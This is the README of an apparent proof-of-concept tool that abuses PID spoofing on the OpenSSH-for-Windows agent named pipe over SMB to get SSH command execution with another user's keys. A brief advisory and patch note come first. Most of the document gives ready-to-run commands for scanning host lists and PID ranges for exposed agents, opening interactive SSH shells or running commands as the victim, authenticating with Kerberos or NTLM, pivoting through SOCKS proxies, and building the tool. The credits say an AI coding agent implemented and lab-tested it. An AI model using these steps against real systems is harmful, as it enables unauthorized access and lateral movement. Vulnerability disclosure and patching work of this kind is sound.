# OpenSSH-for-Windows PID Spoofing to RCE

On affected OpenSSH-for-Windows builds, the `\\.\pipe\openssh-ssh-agent` named pipe uses `GetNamedPipeClientProcessId` to identify the user whose agent keys should be accessible.

A remote user who can authenticate to SMB and open the named pipe can supply a spoofed PID in SMB2 requests. If that PID belongs to another user with accessible agent keys, the attacker can request SSH authentication signatures from that user's agent. This can lead to command execution on an SSH server that accepts the key, without exporting the private key.

**Recommendation:** 
An unrelated patch for CVE-2025-27731 addresses this issue by introducing `PIPE_REJECT_REMOTE_CLIENTS` available in OpenSSH-for-Windows `9.8.2.0p2-Preview`, released April 8, 2025.

# Usage

The tool has two modes:

- `analyze` authenticates to SMB and opens the agent named pipe using PID 4. Add `--find-users` to scan for accessible agent identities.
- `exploit` opens one known PID and uses the accessible agent to authenticate to an SSH destination.

Credentials are positional and must appear before the flags. Quote the entire `DOMAIN\user:password` value.

## Analyze

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST
```

Check multiple hosts:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --hosts hosts.txt
```

The default check opens the pipe once with PID 4 and prints one result per host:

```text
[+] WIN01.EXAMPLE.TEST: vulnerable
[-] WIN02.EXAMPLE.TEST: not vulnerable
```

`vulnerable` means the agent pipe accepted a remote SMB open. `not vulnerable` means the check did not establish remote access. Add `--debug` to see connection, authentication, pipe, and scan details, including why a check failed. The quick check does not establish that another user's keys are available.

Add `--find-users` to search `4-10000` in steps of four, reusing the same authenticated SMB session:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --find-users \
  --debug
```

Change the range with `--scan-pids`, which requires `--find-users`:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --find-users \
  --scan-pids 4-65535 \
  --debug \
  --timeout 30m
```

With `--debug`, results include the accessible username, PID, and a ready-to-run exploit command. `--json` also includes any discovered users. Usernames are inferred from agent-key comments; successful SSH authentication confirms that the key works for the destination.

## Exploitation

Use a PID returned by `analyze --find-users`:

```sh
./ssh-poc exploit 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --target-host WIN01.EXAMPLE.TEST \
  --pid 2500
```

This opens an interactive SSH terminal. To run one command:

```sh
./ssh-poc exploit 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --target-host WIN01.EXAMPLE.TEST \
  --pid 2500 \
  --command whoami
```

`--host` identifies the Windows machine providing the agent. `--target-host` identifies the SSH server that accepts the key; it can be a different machine.

The SSH username is inferred from the agent's key comments. Override it with `--ssh-user 'EXAMPLE\admin'` if the comments are missing, ambiguous, or name a different login account.

Exploit mode does not scan PIDs.

# Additional Options

- `--ssh-port PORT` changes the SSH destination port from `22`.
- `--host-key SHA256:...` pins the SSH server's host key. Without it, the presented fingerprint is printed and accepted.
- `--timeout 3m` sets the timeout per target. Interactive sessions have no time limit after the SSH session opens.
- `--json` produces one JSON result per analyzed host.
- `--debug` shows detailed analysis progress, errors, users, and exploit commands.
- `NO_COLOR=1` disables colored output.
- `--help` shows all available options.

## Kerberos

NTLM is the default. Add `--auth kerberos` and `--kdc` to use Kerberos.

With a password:

```sh
./ssh-poc analyze 'EXAMPLE.TEST\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --auth kerberos \
  --kdc 192.0.2.10
```

With an existing TGT:

```sh
KRB5CCNAME=FILE:user.ccache ./ssh-poc analyze 'EXAMPLE.TEST\user' \
  --host WIN01.EXAMPLE.TEST \
  --auth kerberos \
  --kdc 192.0.2.10
```

- Kerberos requires a hostname for `--host`. Use the machine's DNS FQDN; IP targets are rejected.
- In a hosts file, an invalid IP entry fails individually and processing continues.
- `--kdc` is required. The tool obtains a TGT when a password is supplied, then requests a `cifs/HOSTNAME` service ticket before authenticating to SMB.
- Omit `:password` to use `KRB5CCNAME`. Only `FILE:` caches and bare cache-file paths are supported.
- The cached username must match the supplied username. The domain may be the full realm or its first label.
- DNS defaults to the specified KDC on port `53`. Override it with `--ns SERVER` or `--ns SERVER:PORT`.
- Use an IP address for `--kdc` or `--ns` if the system cannot resolve the domain controller.

## SOCKS

Both modes accept `--socks`:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --socks socks5h://127.0.0.1:1080
```

- `socks5://` resolves destination names in the tool.
- `socks5h://` passes destination hostnames to the proxy for resolution.
- SMB, SSH, Kerberos, and DNS traffic use the proxy. Kerberos and DNS use TCP.
- `--ns` controls DNS lookups performed by the tool. With `socks5h`, ordinary destination names are resolved by the proxy.
- The proxy's own hostname uses the system resolver.
- Proxy authentication is supported: `socks5h://user:password@proxy:1080`. URL-encode reserved characters in the username or password.
- Proxy failures do not fall back to direct connections.
- Exploit commands printed by `analyze` preserve `--socks`.

# Building on Linux

Install Go 1.24 or newer, then run these commands from the repository root:

```sh
go version
cd src
go test -mod=vendor ./...
go vet -mod=vendor ./...
CGO_ENABLED=0 go build -mod=vendor -trimpath -o ../ssh-poc .
cd ..
./ssh-poc --help
```

This builds a standalone executable for your current Linux architecture, including x86-64 and ARM64.

Keep the supplied `vendor` directory. It contains the Manticore changes required by the PoC; running `go mod vendor` would overwrite them.

Optionally, install the binary in your path:

```sh
sudo install -m 0755 ssh-poc /usr/local/bin/ssh-poc
ssh-poc --help
```

# Credit

- [The Manticore Project](https://github.com/TheManticoreProject/Manticore) — SMB, NTLM, and native Kerberos support. This project uses Manticore v1.1.6 with vendored PID and transport changes.
- [OpenAI Codex](https://openai.com/codex/) — implementation, CLI refinement, tests, documentation, and live lab validation, guided by the repository author's research and requirements.
- The Go project — [`x/crypto/ssh`](https://pkg.go.dev/golang.org/x/crypto/ssh), [`x/net/proxy`](https://pkg.go.dev/golang.org/x/net/proxy), and [`x/term`](https://pkg.go.dev/golang.org/x/term).
